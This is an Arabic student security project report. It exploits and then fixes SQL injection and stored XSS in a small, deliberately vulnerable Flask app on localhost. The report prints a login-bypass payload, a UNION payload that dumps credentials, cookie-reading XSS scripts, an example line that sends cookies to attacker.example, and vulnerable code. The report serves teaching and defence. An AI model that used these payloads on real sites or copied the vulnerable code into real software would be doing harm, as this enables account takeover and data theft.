# تأمين تطبيق ويب: استغلال وإصلاح ثغرتَي SQL Injection و XSS

**مشروع مادة: Information Security — ٢٠ درجة**

| | |
|---|---|
| الطالب | أحمد السعيد حسن |
| الرقم الجامعي | ____________ |
| الكلية | حاسبات ومعلومات — هندسة البرمجيات |
| القسم / الشعبة | ____________ |
| إشراف | ____________ |
| تاريخ التسليم | ١٥ ديسمبر ٢٠٢٦ |

---

## ١. المقدمة والهدف

مشروع زي ده مش تقرير نظري. الهدف إننا **نشوف الثغرة بتحصل قدامنا**، نستغلّها بإيدينا، وبعدها نصلّحها ونثبت إن نفس الهجوم بقى بيفشل.

الفكرة كلها مبنية على سؤال واحد: إيه الفرق بين كود شغّال وكود آمن؟ الكودين ممكن يبقوا شبه بعض حرفياً، والفرق يبقى سطر واحد — طريقة تمرير المدخلات للاستعلام، أو طريقة عرض المخرجات على الصفحة. المشروع ده بيوريك السطر ده بعينه.

**الهدف العام:** بناء تطبيق ويب صغير (تسجيل دخول + تعليقات) فيه ثغرتان مقصودتان، وتوثيق استغلالهما، ثم إصلاحهما وإثبات فشل نفس الهجمات على النسخة المصلّحة.

**الأهداف التفصيلية:**

1. بناء نسخة **مصابة** (Vulnerable) فيها SQL Injection في فورم الدخول و Stored XSS في التعليقات.
2. تنفيذ هجوم **Login Bypass** والهجوم **UNION-based Data Extraction** وتوثيقهما بسكرين شوتس حقيقية.
3. تنفيذ هجوم **Stored XSS** يُظهر تنفيذ كود JavaScript في متصفح الضحية وسرقة كوكي.
4. بناء نسخة **مصلّحة** (Hardened) بتستخدم Prepared Statements، وتشفير كلمات المرور، و Output Encoding، وسياسة CSP.
5. إعادة تنفيذ **نفس الهجمات** على النسخة المصلّحة وإثبات فشلها بنفس السكرين شوتس.
6. تسجيل محاولات الهجوم في Audit Log كنموذج للكشف (Detection) مش الحماية بس.

---

## ٢. نطاق العمل والاعتبارات الأخلاقية

- كل الاختبارات اتنفذت على **جهاز محلي معزول** (loopback `127.0.0.1`)، على قاعدة بيانات تجريبية فيها بيانات وهمية.
- **مفيش أي هجوم** اتنفذ على موقع حقيقي، ولا على شبكة الجامعة، ولا على أي نظام مش ملك لصاحب المشروع.
- الهدف تعليمي بحت: فهم آلية الثغرة من جوه، علشان نكتب كود بيحمي منها.
- نفس الأسلوب لو اتنفذ على موقع تاني بدون تصريح كتابي، يبقى **جريمة** بموجب قوانين مكافحة جرائم تقنية المعلومات. الاختبار الأخلاقي (Ethical Testing) محتاج تفويض (Authorization) مكتوب وبنطاق محدد.

---

## ٣. بيئة العمل والأدوات

| العنصر | التفاصيل |
|---|---|
| نظام التشغيل | Linux (بيئة معزولة) |
| لغة التطبيق | Python 3.10 |
| إطار العمل | Flask 3.1.3 |
| قاعدة البيانات | SQLite 3.37 (ملف محلي) |
| الخادم | Werkzeug development server على `127.0.0.1` |
| المتصفح المستخدم في الاختبار | Google Chrome 159 (Headless) |
| أداة أخذ السكرين شوتس | Puppeteer (تحكم آلي في المتصفح) |
| أداة فحص الهيدرز | cURL |

**هيكل المشروع:**

```
security-project/
├── app/
│   ├── vuln_app.py          # النسخة المصابة  (port 5001)
│   ├── secure_app.py        # النسخة المصلّحة (port 5002)
│   ├── templates/vuln/      # صفحات النسخة المصابة
│   ├── templates/secure/    # صفحات النسخة المصلّحة
│   └── static/style.css
├── screenshots/             # ١٣ سكرين شوت للأدلة
├── evidence/                # إثباتات إضافية (dialog, headers, executed SQL)
├── tools/shots.mjs          # سكربت أخذ السكرين شوتس (Puppeteer)
└── report/report.md         # التقرير
```

**طريقة التشغيل:**

```bash
cd app
python3 vuln_app.py     # النسخة المصابة   -> http://127.0.0.1:5001
python3 secure_app.py   # النسخة المصلّحة  -> http://127.0.0.1:5002
```

**حسابات الاختبار (بيانات وهمية):**

| Username | Password | Role |
|---|---|---|
| `admin` | `P@ssw0rd123` | admin |
| `ahmed` | `123456` | student |

---

## ٤. التطبيق المستهدف: MiniBlog

تطبيق ويب صغير فيه صفحتين وظيفيتين:

1. **صفحة تسجيل الدخول** `/login` — بتستقبل `username` و `password` وبتدور على المستخدم في جدول `users`.
2. **صفحة التعليقات** `/` — بتعرض كل التعليقات، وفيها فورم لإضافة تعليق جديد (اسم + نص التعليق) متاح لأي زائر.

**مخطط قاعدة البيانات:**

```sql
CREATE TABLE users(
    id INTEGER PRIMARY KEY,
    username TEXT,
    password TEXT,          -- نص صريح (plaintext) في النسخة المصابة
    role TEXT
);

CREATE TABLE comments(
    id INTEGER PRIMARY KEY,
    author TEXT,
    body TEXT,
    created_at TEXT
);
```

التطبيق صغير عن قصد. مفيش داعي لتطبيق كبير علشان نورّي الثغرة — الثغرتين دول بيظهروا في أي تطبيق حقيقي فيه فورم دخول وقسم تعليقات، وده تقريباً كل موقع على الإنترنت.

---

## ٥. الثغرة الأولى: SQL Injection

### ٥.١ إيه هي وليه بتحصل؟

SQL Injection بتحصل لما **مدخلات المستخدم تتدمج مع نص الاستعلام** بدل ما تتبعت كقيمة منفصلة. ساعتها الـ Database Engine مش قادر يفرّق بين "الكود اللي أنا كتبته" و "البيانات اللي المستخدم بعتها"، فلو المستخدم بعت علامة اقتباس `'` أو `--`، الاستعلام بيتفسّر بشكل تاني خالص.

**الكود المصاب** (`app/vuln_app.py`):

```python
username = request.form.get("username", "")
password = request.form.get("password", "")

query = "SELECT id, username, role FROM users WHERE username = '%s' AND password = '%s'" % (username, password)
row = con.execute(query).fetchone()
```

المشكلة في السطر التالت: `%` بتدمج النصين جوه نص الاستعلام. لو المستخدم كتب `'`، الاستعلام بيقفل النص ويبدأ يفسّر اللي بعده كـ **كود SQL**.

![صفحة تسجيل الدخول في النسخة المصابة](../screenshots/01_vuln_login.png)

*شكل (١): صفحة تسجيل الدخول في النسخة المصابة — الفورم عادي جداً، والثغرة كلها في الكود مش في الشكل.*

---

### ٥.٢ الاستغلال الأول: تجاوز تسجيل الدخول (Authentication Bypass)

**الـ Payload:**

```
' OR 1=1 --
```

**بيتبعت في خانة اسم المستخدم، وأي كلمة مرور.**

**الاستعلام اللي بيتكوّن فعلياً على الداتابيز:**

```sql
SELECT id, username, role FROM users WHERE username = '' OR 1=1 --' AND password = 'anything'
```

**شرح السطر ده حتة حتة:**

| الجزء | الوظيفة |
|---|---|
| `'` | بتقفل النص بتاع `username` بدري، فباقي الـ Payload بيتفسّر كـ SQL |
| `OR 1=1` | شرط صحيح دايماً، فبيرجّع **كل** صفوف جدول `users` |
| `--` | بتعلّق باقي السطر، فشرط كلمة المرور بيتشال بالكامل |

النتيجة: أول صف بيرجع من الجدول هو `admin`، والكود بيعمل `session` على أساسه. المستخدم دخل كـ **admin** وهو مش عارف كلمة المرور أصلاً.

![الـ Payload مكتوب في الفورم](../screenshots/02_sqli_bypass_payload.png)

*شكل (٢): الـ Payload `' OR 1=1 --` مكتوب في خانة اسم المستخدم وكلمة المرور أي حاجة.*

![الدخول كـ admin بدون كلمة مرور](../screenshots/03_sqli_bypass_result.png)

*شكل (٣): بعد الضغط على "دخول" — التطبيق فتح جلسة للـ admin. المستخدم مسجّل الدخول بصلاحية admin من غير ما يعرف كلمة المرور.*

---

### ٥.٣ الاستغلال الثاني: سحب بيانات المستخدمين (UNION-based Data Extraction)

التجاوز لوحده كفاية نظرياً، لكن الأخطر إننا نقدر **نقرأ الجدول كله**. الاستعلام الأصلي بيرجّع ٣ أعمدة (`id, username, role`)، فبنستخدم `UNION SELECT` علشان نضيف صف من عندنا بنفس عدد الأعمدة.

**الـ Payload:**

```sql
' UNION SELECT 1, group_concat(username || ':' || password), 3 FROM users --
```

**شرح:**

- `UNION SELECT` بتضيف نتيجة استعلام تاني على نتيجة الاستعلام الأصلي، بشرط **نفس عدد الأعمدة**.
- `group_concat(username || ':' || password)` بتجمع كل أسماء المستخدمين وكلمات المرور في نص واحد مفصول بفاصلة.
- الرقم `1` و `3` مجرد قيم ثابتة علشان نكمل عدد الأعمدة.

النتيجة إن التطبيق بيعرض اللي رجع من الاستعلام في شريط الجلسة، فبيظهر قدامنا **جدول المستخدمين كامل بكلمات المرور**.

![الـ Payload في الفورم](../screenshots/04_sqli_union_payload.png)

*شكل (٤): الـ UNION Payload مكتوب في خانة اسم المستخدم.*

![سحب بيانات المستخدمين](../screenshots/05_sqli_union_dump.png)

*شكل (٥): التطبيق عرض نتيجة الاستعلام كأنها اسم المستخدم — والنتيجة هي `admin:P@ssw0rd123,ahmed:123456`. كل الحسابات وكلمات المرور بقت معروفة.*

**ملاحظة مهمة:** كلمات المرور كانت متخزنة **نص صريح (plaintext)**، فالـ Dump ده مش مجرد Hash — ده الباسورد نفسه. لو المستخدم بيستخدم نفس الباسورد في مكان تاني (وهو بيعمل كده)، تبقى المشكلة خرجت من التطبيق ده لبقية حياته الرقمية.

![الاستعلام اللي اتبنى من غير Prepared Statement](../screenshots/06_sqli_query_built.png)

*شكل (٦): محاولة دخول فاشلة، وصندوق الـ Debug بيوري الاستعلام اللي اتبنى فعلاً: `SELECT id, username, role FROM users WHERE username = 'admin' AND '1'='2' AND password = 'wrongpass'`. المدخل بقى جزء من نص الاستعلام — وده جوهر الثغرة.*

---

### ٥.٤ التأثير (Impact)

| عنصر الـ CIA Triad | التأثير |
|---|---|
| **Confidentiality** | سحب جدول المستخدمين كامل، وأي جدول تاني بنفس الطريقة |
| **Integrity** | ممكن بالـ Payload المناسب تعديل أو حذف بيانات (`UPDATE` / `DELETE` عبر `;` أو `UNION`) |
| **Availability** | ممكن تعطيل الداتابيز أو إسقاط الجداول لو صلاحيات المستخدم عالية |

وفي حالات حقيقية، الثغرة دي بتفتح الباب لـ **Authentication Bypass** كامل، و **Privilege Escalation** لو فيه مستخدم بصلاحية أعلى، و **Credential Stuffing** على مواقع تانية.

---

### ٥.٥ الإصلاح (Mitigation)

**الفكرة الأساسية: نفصل الكود عن البيانات.** بدل ما نبني نص الاستعلام، بنبعت الاستعلام بـ **placeholders** (`?`) والقيم في tuple منفصل. الـ Database Driver بيبعت هيكل الاستعلام أول، وبعدين القيم — فأي `'` أو `--` جوه القيمة بتتعامل كـ **نص عادي** ومستحيل تغيّر معنى الاستعلام.

**الكود المصلّح** (`app/secure_app.py`):

```python
# قبل — Vulnerable
query = "SELECT id, username, role FROM users WHERE username = '%s' AND password = '%s'" % (username, password)
row = con.execute(query).fetchone()

# بعد — Parameterized Query
row = con.execute(
    "SELECT id, username, role, password_hash FROM users WHERE username = ?",
    (username,)
).fetchone()

ok = row is not None and check_password_hash(row["password_hash"], password)
```

**نقطتين مهمين في الكود اللي فوق:**

1. **`?` placeholder** — المدخل بيروح كـ parameter، مش جزء من نص الاستعلام.
2. **`check_password_hash`** — بدل ما نقارن الباسورد نص صريح، بنخزّنه `PBKDF2-SHA256` مع Salt عشوائي، والمقارنة بتحصل على الـ Hash. يعني حتى لو الداتابيز اتسرقت، الباسوردات مش بتظهر.

```python
# تخزين الباسورد عند الإنشاء
generate_password_hash("P@ssw0rd123", method="pbkdf2:sha256")
```

**إثبات إن الهجوم بقى بيفشل:**

![نفس الـ Payload على النسخة المصلّحة](../screenshots/10_secure_sqli_attempt.png)

*شكل (٧): نفس الـ Payload `' OR 1=1 --` في نسخة الكود المصلّح.*

![رفض المحاولة](../screenshots/11_secure_sqli_failed.png)

*شكل (٨): التطبيق رفض المحاولة. الـ `' OR 1=1 --` اتعامل معاه كنص عادي — مفيش مستخدم اسمه كده، فمفيش جلسة واتفتحت.*

**دفاع إضافي (Defense in Depth):**

- **Rate limiting:** ٥ محاولات في الدقيقة لكل IP، وبعدها حجب مؤقت (HTTP 429). بيمنع الـ Brute Force والتجريب الآلي.
- **رسالة خطأ عامة:** "اسم المستخدم أو كلمة المرور غير صحيحة" — من غير تحديد أي واحد منهم الغلط (يمنع User Enumeration).
- **Audit Log:** كل محاولة دخول بتتسجل بالـ IP والوقت والنتيجة.

![سجل محاولات الدخول](../screenshots/12_secure_audit_log.png)

*شكل (٩): سجل الأمان في النسخة المصلّحة — محاولتين Injection اتسجلوا كـ `failed` مع الـ Payload نفسه والـ IP والوقت، والدخول الشرعي اللي بعدهم اتسجل كـ `success`. الحماية لوحدها مش كفاية؛ لازم نعرف إن حد بيحاول.*

---

## ٦. الثغرة الثانية: Cross-Site Scripting (Stored XSS)

### ٦.١ إيه هي وليه بتحصل؟

XSS بتحصل لما التطبيق **يعرض بيانات المستخدم على الصفحة من غير Output Encoding**، فالمتصفح بيفتكر إنها جزء من الـ HTML ويشغّلها. لو البيانات دي فيها `<script>`، المتصفح بينفّذه — والمتصفح مش بيعرف إن السكربت ده مش من صاحب الموقع.

في حالتنا النوع **Stored XSS**: الـ Payload بيتخزن في الداتابيز، وبيتنفّذ عند **كل زائر** بيفتح الصفحة — يعني مش محتاج تبعت لينك لحد، الصفحة نفسها هي الفخ.

**الكود المصاب** (`app/templates/vuln/home.html`):

```html
<div class="body">{{ c['body']|safe }}</div>
```

كلمة `safe` في Jinja2 معناها: "اعرض النص ده زي ما هو، من غير escaping". يعني لو التعليق فيه `<script>`، الـ HTML هيطلع للمتصفح كما هو والـ JavaScript هيتنفّذ.

---

### ٦.٢ الاستغلال

**الـ Payload الأول (إثبات تنفيذ الكود):**

```html
<script>alert('Cookies: ' + document.cookie)</script>
```

ده أبسط دليل إن الكود اتنفّذ: مربع حوار (Dialog) بيظهر لكل زائر، وجواه محتوى الكوكي.

**الدليل الحقيقي من المتصفح** (اتسجل من الـ Dialog نفسه، موجود في `evidence/xss_alert_dialog.json`):

```
type:    alert
message: Cookies: remember_me=admin|admin
```

يعني السكربت قرأ الكوكي بتاع المستخدم **من جوه متصفحه** وبعتها في الرسالة. في هجوم حقيقي، السطر ده بيبقى `fetch('http://attacker.example/steal?c=' + document.cookie)`، والكوكي بتوصل لسيرفر المهاجم، وبعدها بيستخدمها علشان ينتحل جلسة الضحية (Session Hijacking).

**الـ Payload الثاني (تغيير الصفحة + سرقة الكوكي في نفس الوقت):**

```html
<script>
document.body.insertAdjacentHTML('afterbegin',
  '<div style="background:#c0392b;color:#fff;padding:18px;text-align:center;font:800 19px sans-serif">
     XSS executed — this page was modified by a comment<br>
     <span style="font:400 14px monospace">stolen cookie: ' + document.cookie + '</span>
   </div>');
</script>
```

![الـ Payload مكتوب في خانة التعليق](../screenshots/07_xss_payload_typed.png)

*شكل (١٠): الـ XSS Payload مكتوب في خانة التعليق — أي زائر عادي يقدر يكتبه.*

![التنفيذ](../screenshots/08_xss_executed.png)

*شكل (١١): الصفحة بعد إعادة التحميل — السكربت اتنفّذ: ظهر شريط أحمر فوق الصفحة ("XSS executed — this page was modified by a comment")، وجواه قيمة الكوكي اللي السكربت قرأها: `remember_me=admin|admin`. مفيش أي تدخل من صاحب الموقع.*

---

### ٦.٣ التأثير (Impact)

| الهجوم | النتيجة |
|---|---|
| **Session Hijacking** | سرقة الكوكي واستخدامها للدخول بحساب الضحية |
| **Defacement** | تغيير شكل الصفحة بالكامل (زي اللي حصل في شكل ١١) |
| **Phishing** | حقن فورم دخول مزوّر جوه الصفحة الأصلية — الضحية بيثق في الدومين ويسلّم بياناته |
| **Keylogging** | تسجيل كل ضغطة زرار في الصفحة |
| **Worm** | سكربت بيعيد نشر نفسه في تعليقات كل الزوار — انتشار تلقائي |

خطر Stored XSS تحديداً إنه **دائم**: التعليق بيفضل في الداتابيز، والـ Payload بيتنفّذ مع كل زيارة لحد ما حد يمسحه.

---

### ٦.٤ الإصلاح (Mitigation)

الإصلاح هنا في مكانين مختلفين، والاتنين مهمين:

**(١) Output Encoding — الإصلاح الأساسي:**

بنشيل `|safe` من الـ Template، فـ Jinja2 بيرجع لسلوكه الافتراضي: **Autoescaping**. أي `<` `>` `&` `"` `'` بتتحوّل لـ HTML Entities (`&lt;` `&gt;` …)، فالمتصفح بيعرضها **كنص** مش كـ كود.

```html
<!-- قبل — Vulnerable -->
<div class="body">{{ c['body']|safe }}</div>

<!-- بعد — Hardened: autoescape الافتراضي -->
<div class="body" dir="auto">{{ c['body'] }}</div>
```

قاعدة مهمة: **الـ Escaping بيحصل عند العرض (Output)، مش عند التخزين**. تخزين النص زي ما هو مع escaping عند العرض بيخليك تقدر تعرض نفس البيانات في سياق تاني (JSON مثلاً) بطريقة مناسبة ليه.

**(٢) Content-Security-Policy — خط دفاع تاني:**

لو الـ Escaping فشل في مكان ما، الـ CSP بيمنع تنفيذ أي سكربت مش من نفس الموقع:

```python
resp.headers["Content-Security-Policy"] = (
    "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; "
    "img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'"
)
```

**(٣) حماية الكوكي:**

```python
SESSION_COOKIE_HTTPONLY = True     # JavaScript مش قادر يقرأ كوكي الجلسة
SESSION_COOKIE_SAMESITE = "Lax"    # تقليل خطر CSRF
```

`HttpOnly` لوحدها مش بتمنع XSS، لكنها بتمنع أخطر نتيجة ليها: سرقة كوكي الجلسة.

**إثبات إن الهجوم بقى بيفشل:**

![نفس الـ Payload على النسخة المصلّحة](../screenshots/13_secure_xss_escaped.png)

*شكل (١٢): نفس الـ Payload بالحرف على النسخة المصلّحة — اتعرض كنص عادي (`<script>...` ظاهر بالكامل)، مفيش شريط أحمر، مفيش تنفيذ، والصفحة سليمة. الفرق سطر واحد في الـ Template.*

---

## ٧. المقارنة النهائية: قبل وبعد

| العنصر | النسخة المصابة (Vulnerable) | النسخة المصلّحة (Hardened) |
|---|---|---|
| بناء استعلام الدخول | دمج نصوص `%` | Prepared Statement `?` |
| تخزين كلمة المرور | نص صريح (plaintext) | PBKDF2-SHA256 + Salt |
| عرض التعليقات | `{{ body|safe }}` | `{{ body }}` + Autoescape |
| سياسة المحتوى | مفيش | CSP `script-src 'self'` |
| كوكي الجلسة | قابل للقراءة من JavaScript | `HttpOnly` + `SameSite=Lax` |
| هيدرز حماية | مفيش | `X-Content-Type-Options`, `X-Frame-Options`, `Referrer-Policy` |
| محاولات الدخول | مفتوحة بلا حدود | Rate limit (٥/دقيقة) + Audit Log |
| نتيجة `' OR 1=1 --` | دخول كـ admin ✅ | مرفوض ❌ |
| نتيجة `' UNION SELECT …` | سحب كل المستخدمين ✅ | مرفوض ❌ |
| نتيجة `<script>alert(...)</script>` | اتنفّذ ✅ | اتعرض كنص ❌ |

**الهيدرز الفعلية من النسخة المصلّحة** (من `evidence/headers_secure.txt`):

```
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline';
                         img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Referrer-Policy: no-referrer
```

![صفحة الدخول في النسخة المصلّحة](../screenshots/09_secure_login.png)

*شكل (١٣): صفحة الدخول في النسخة المصلّحة — نفس الشكل، والفرق كله في الكود: Prepared Statement، وتخزين الـ Hash، وسجل الأمان.*

![الدخول بالبيانات الصحيحة على النسخة المصلّحة](../screenshots/14_secure_login_success.png)

*شكل (١٤): الدخول بالبيانات الصحيحة (admin / P@ssw0rd123) على النسخة المصلّحة شغّال عادي. الإصلاح مش بيمنع المستخدم الشرعي — الإصلاح بيمنع المدخل اللي بيغيّر معنى الاستعلام، وبس.*

**إثبات على مستوى الكوكي** (من `evidence/secure_cookies.json` بعد تسجيل دخول ناجح):

```json
{ "name": "session", "httpOnly": true, "sameSite": "Lax" }
```

يعني حتى لو XSS اتنفّذ في الصفحة، السكربت مش هيقدر يقرأ كوكي الجلسة.

---

## ٨. قائمة التحقق للتطوير الآمن (Secure Coding Checklist)

اللي اتعمل في المشروع ده نقطة بداية، مش نهاية. أي تطبيق حقيقي محتاج القائمة دي:

**على مستوى الكود:**
- [x] **Parameterized Queries** في كل استعلام — ممنوع دمج مدخلات المستخدم في نص SQL، حتى في استعلام "بسيط".
- [x] **Output Encoding** حسب السياق (HTML / Attribute / JS / URL) — Jinja2 بيعملها تلقائي، وممنوع `|safe` على بيانات المستخدم.
- [x] **تشفير كلمات المرور** بـ PBKDF2 / bcrypt / Argon2id مع Salt، وممنوع MD5/SHA1.
- [x] **رسائل خطأ عامة** للمستخدم، والتفاصيل في الـ Logs بس (يمنع User Enumeration وتسريب معلومات).
- [x] **Server-side Validation** لكل مدخل، مع حدود للطول والنوع.

**على مستوى الجلسات والكوكيز:**
- [x] `HttpOnly` + `Secure` + `SameSite` للكوكيز.
- [x] توليد `secret_key` عشوائي قوي (الكود المصلّح بيستخدم `os.urandom(32)` بدل نص ثابت).
- [ ] انتهاء صلاحية الجلسة (Session Timeout) بعد فترة خمول.

**على مستوى البنية التحتية:**
- [x] **CSP** وهيدرز حماية (`X-Frame-Options`, `X-Content-Type-Options`, `Referrer-Policy`).
- [ ] **HTTPS** إجباري في الإنتاج + HSTS.
- [ ] **Least Privilege** لمستخدم الداتابيز: مستخدم التطبيق مالوش صلاحية `DROP` أو `ALTER`.
- [x] **Rate Limiting** على الدخول، وتوسيعه على أي endpoint حسّاس.
- [x] **Audit Logging** لمحاولات الدخول والأخطاء الأمنية.

**على مستوى العملية (Process):**
- [ ] **Code Review** لأي كود بيتعامل مع مدخلات المستخدم أو الاستعلامات.
- [ ] **SAST / DAST** في الـ CI/CD (زي Semgrep و OWASP ZAP).
- [ ] **تحديث المكتبات** بانتظام (Dependency Scanning).
- [ ] **اختبار اختراق دوري** بصلاحية مكتوبة ونطاق محدد.

---

## ٩. القيود والعمل المستقبلي

- الاختبار اتعمل على **SQLite**؛ نفس المبدأ ينطبق على MySQL / PostgreSQL، لكن الـ Payloads بتختلف في syntax (مثلاً `#` بدل `--` في MySQL، و `information_schema` في سحب أسماء الجداول).
- الـ **Rate limiting** الحالي في الذاكرة (in-memory)، ومناسب لتطبيق صفحة واحدة؛ في الإنتاج محتاج Redis أو حاجة مشتركة بين السيرفرات.
- مفيش اختبار لـ **CSRF** أو **IDOR** أو **File Upload** — دي ثغرات تانية تستاهل مشروع لوحده.
- خطوة تالية منطقية: تشغيل **OWASP ZAP** على النسخة المصابة والنسخة المصلّحة، ومقارنة التقريرين — ده بيحوّل المشروع من "إثبات يدوي" لـ "اختبار آلي موثّق".

---

## ١٠. الخلاصة

المشروع ده ورّى إن الفرق بين تطبيق مكشوف وتطبيق آمن **مش فرق في الحجم ولا في التعقيد** — الفرق في طريقة تعامل الكود مع المدخلات والمخرجات:

- **SQL Injection** اتحلّت بسطر واحد: بدل ما نبني نص الاستعلام، بنستخدم `?` وبنبعت القيمة لوحدها.
- **XSS** اتحلّت بشيل كلمة واحدة: `|safe`.
- والباقي (hashing، CSP، HttpOnly، rate limiting، logging) طبقات دفاع بتخلي الاختراق أصعب وأبطأ وأوضح.

الدرس الأهم: **الثغرة مش في النية، الثغرة في التفاصيل.** نفس المطوّر ممكن يكتب الكودين؛ واللي بيفرّق إنه يسأل نفسه سؤال واحد قبل ما يكتب أي سطر بياخد بيانات من المستخدم: *"الكلام ده هو كود، ولا بيانات؟"*

---

## ١١. المراجع

1. OWASP Top 10:2021 — **A03:2021 Injection**. <https://owasp.org/Top10/A03_2021-Injection/>
2. OWASP Cheat Sheet Series — **Cross Site Scripting Prevention Cheat Sheet**. <https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>
3. OWASP Cheat Sheet Series — **SQL Injection Prevention Cheat Sheet**. <https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html>
4. PortSwigger Web Security Academy — **SQL injection UNION attacks**. <https://portswigger.net/web-security/sql-injection/union-attacks>
5. PortSwigger Web Security Academy — **Cross-site scripting**. <https://portswigger.net/web-security/cross-site-scripting>
6. MITRE — **CWE-89: Improper Neutralization of Special Elements used in an SQL Command**. <https://cwe.mitre.org/data/definitions/89.html>
7. MITRE — **CWE-79: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')**. <https://cwe.mitre.org/data/definitions/79.html>
8. Flask Documentation — **Security Considerations**. <https://flask.palletsprojects.com/en/stable/web-security/>
9. MDN Web Docs — **Content-Security-Policy**. <https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP>
10. Werkzeug Documentation — **Password Hashing**. <https://werkzeug.palletsprojects.com/en/stable/utils/#module-werkzeug.security>

---

## ١٢. الملحق (أ): كل الـ Payloads المستخدمة

| # | الثغرة | الـ Payload | المكان | النتيجة |
|---|---|---|---|---|
| ١ | SQLi | `' OR 1=1 --` | خانة اسم المستخدم | تجاوز الدخول كـ admin |
| ٢ | SQLi | `' UNION SELECT 1, group_concat(username \|\| ':' \|\| password), 3 FROM users --` | خانة اسم المستخدم | سحب جدول المستخدمين كامل |
| ٣ | SQLi | `admin' AND '1'='2` | خانة اسم المستخدم | إظهار الاستعلام اللي اتبنى (Debug) |
| ٤ | XSS | `<script>alert('Cookies: ' + document.cookie)</script>` | خانة التعليق | تنفيذ JavaScript + قراءة الكوكي |
| ٥ | XSS | `<script>document.body.insertAdjacentHTML('afterbegin', '<div style="…">XSS executed…' + document.cookie + '…</div>')</script>` | خانة التعليق | تغيير الصفحة + سرقة الكوكي |

## ١٣. الملحق (ب): فهرس السكرين شوتس

| الملف | الوصف |
|---|---|
| `01_vuln_login.png` | صفحة تسجيل الدخول — النسخة المصابة |
| `02_sqli_bypass_payload.png` | Payload التجاوز مكتوب في الفورم |
| `03_sqli_bypass_result.png` | الدخول كـ admin بدون كلمة مرور |
| `04_sqli_union_payload.png` | UNION Payload مكتوب في الفورم |
| `05_sqli_union_dump.png` | سحب أسماء المستخدمين وكلمات المرور |
| `06_sqli_query_built.png` | الاستعلام اللي اتبنى بدمج النصوص (Debug) |
| `07_xss_payload_typed.png` | XSS Payload مكتوب في خانة التعليق |
| `08_xss_executed.png` | تنفيذ الـ XSS: تغيير الصفحة + قراءة الكوكي |
| `09_secure_login.png` | صفحة تسجيل الدخول — النسخة المصلّحة |
| `10_secure_sqli_attempt.png` | نفس Payload التجاوز على النسخة المصلّحة |
| `11_secure_sqli_failed.png` | المحاولة مرفوضة |
| `12_secure_audit_log.png` | سجل محاولات الدخول (Audit Log) |
| `13_secure_xss_escaped.png` | نفس XSS Payload اتعرض كنص — مفيش تنفيذ |
| `14_secure_login_success.png` | الدخول بالبيانات الصحيحة على النسخة المصلّحة |

**ملفات إثبات إضافية في `evidence/`:**

| الملف | المحتوى |
|---|---|
| `xss_alert_dialog.json` | نص الـ Dialog اللي ظهر فعلاً في المتصفح + الـ URL |
| `executed_sql.json` | الاستعلام اللي اتبنى من الـ Payload + قيمة الكوكي اللي قرأها السكربت |
| `headers_secure.txt` / `headers_vuln.txt` | الهيدرز الفعلية من السيرفرين |
| `secure_cookies.json` | خصائص الكوكيز في النسخة المصلّحة (HttpOnly / SameSite) |
| `screenshots_manifest.json` | قائمة السكرين شوتس مع الـ URL وتوقيت كل واحد |
